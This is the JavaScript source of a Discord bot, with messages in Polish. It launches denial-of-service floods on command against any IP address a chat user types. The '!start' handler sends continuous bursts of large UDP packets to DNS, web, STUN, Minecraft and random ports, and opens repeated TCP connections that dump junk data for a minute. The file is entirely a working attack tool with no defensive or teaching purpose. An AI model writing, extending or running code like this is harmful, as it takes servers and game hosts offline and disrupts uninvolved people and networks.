const { Client, GatewayIntentBits } = require('discord.js');
const dgram = require('dgram');
const net = require('net');

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.MessageContent,
        GatewayIntentBits.GuildMessages
    ]
});

let attackActive = false;
let attackInterval = null;
let packetCount = 0;
let currentTarget = null;

function stopAttack() {
    attackActive = false;
    if (attackInterval) clearInterval(attackInterval);
    packetCount = 0;
    currentTarget = null;
}

function launchAttack(targetIP, messageChannel) {
    packetCount = 0;
    currentTarget = targetIP;
    
    const udpSocket = dgram.createSocket('udp4');
    const floodPacket = Buffer.alloc(4096, 'X');
    
    attackInterval = setInterval(() => {
        if (!attackActive || currentTarget !== targetIP) return;
        
        for (let i = 0; i < 500; i++) {
            udpSocket.send(floodPacket, 0, floodPacket.length, 53, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 80, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 443, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 3478, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 25565, targetIP);
            udpSocket.send(floodPacket, 0, floodPacket.length, 19132, targetIP);
            
            const randomPort = Math.floor(Math.random() * 65535);
            udpSocket.send(floodPacket, 0, floodPacket.length, randomPort, targetIP);
            
            const socket = new net.Socket();
            socket.connect(80, targetIP, () => {
                socket.write(Buffer.alloc(65535, 'F'));
            });
            socket.on('error', () => {});
            setTimeout(() => socket.destroy(), 50);
            
            packetCount++;
        }
    }, 1);
}

client.once('ready', () => {
    console.log(`✅ Zalogowano jako ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
    if (message.author.bot) return;

    if (message.content.startsWith('!start')) {
        const args = message.content.split(' ');
        const targetIP = args[1];
        
        if (!targetIP) {
            return message.reply('❌ Podaj IP: `!start <IP>`');
        }
        
        const ipRegex = /^(\d{1,3}\.){3}\d{1,3}$/;
        if (!ipRegex.test(targetIP)) {
            return message.reply('❌ Niepoprawny adres IP');
        }
        
        if (attackActive) {
            stopAttack();
            await message.reply('🛑 Zatrzymano poprzedni atak');
            await new Promise(r => setTimeout(r, 1000));
        }
        
        attackActive = true;
        await message.reply(`🔥 ATAK NA ${targetIP} - START!`);
        launchAttack(targetIP, message.channel);
        
        setTimeout(() => {
            if (attackActive && currentTarget === targetIP) {
                stopAttack();
                message.channel.send(`🛑 ATAK ZAKOŃCZONY - wysłano ~${packetCount} pakietów`);
            }
        }, 60000);
    }
    
    if (message.content === '!stop') {
        if (attackActive) {
            stopAttack();
            message.reply(`🛑 ZATRZYMANO - wysłano ${packetCount} pakietów`);
        } else {
            message.reply('❌ Brak aktywnego ataku');
        }
    }
});

client.login(process.env.TOKEN);
